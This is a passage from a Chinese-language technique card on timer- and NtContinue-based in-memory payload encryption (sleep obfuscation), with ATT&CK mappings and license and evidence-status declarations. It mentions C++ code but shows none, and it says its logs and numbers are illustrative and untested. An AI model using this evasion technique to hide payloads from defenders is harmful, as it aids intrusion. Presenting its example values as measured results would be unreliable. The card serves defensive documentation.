| [MITRE ATT&CK T1027](https://attack.mitre.org/techniques/T1027/)、[T1106](https://attack.mitre.org/techniques/T1106/)、[T1620](https://attack.mitre.org/techniques/T1620/) | 2026-12-23 按技术编号登记关联（未联网抓取页面快照） | 主技术 T1027（内存中载荷加密混淆）、关联 T1106（原生 API `NtContinue`）与 T1620（反射加载/运行期内存技术族关联，本卡注明不实际执行反射加载） | ATT&CK 内容采用 CC BY-SA 4.0；此处仅引用技术编号与名称 |

**许可与证据状态声明**：

- 本卡正文与 12 段 C++ 代码均为原创撰写，按仓库约定以 **MIT** 许可提供；未复制 Cronos（GPL-3.0）、Gargoyle（AGPL-3.0）、AceLdr（MIT）或 Ekko（无明确许可）的源码文件。微软官方文档仅以中文转述参数事实与规则，按 CC BY 4.0 标注来源；ATT&CK 仅引用技术编号与名称。
- 编写与核对日期：2026-12-23。证据状态：**`文档核对`**——代码逻辑、参数顺序、调用链、失败分支、清理顺序与库内文档/归档原文逐条核对过，12 个代码段按顺序拼合（首行段标注注释去留均可）即为 `timer_ntcontinue_sleep.cpp` 单文件；但**未实际运行 MSVC 编译、未在 Windows 10/11 靶机执行、未采集 Sysmon/ETW/ETW-TI/YARA/pe-sieve 任何事件或内存扫描结果**，也未验证具体 EDR 对本机制的告警名称与阈值。卡内给出的 JSONL 日志、熵值与耗时数值均为说明性格式示例，不是实测记录。



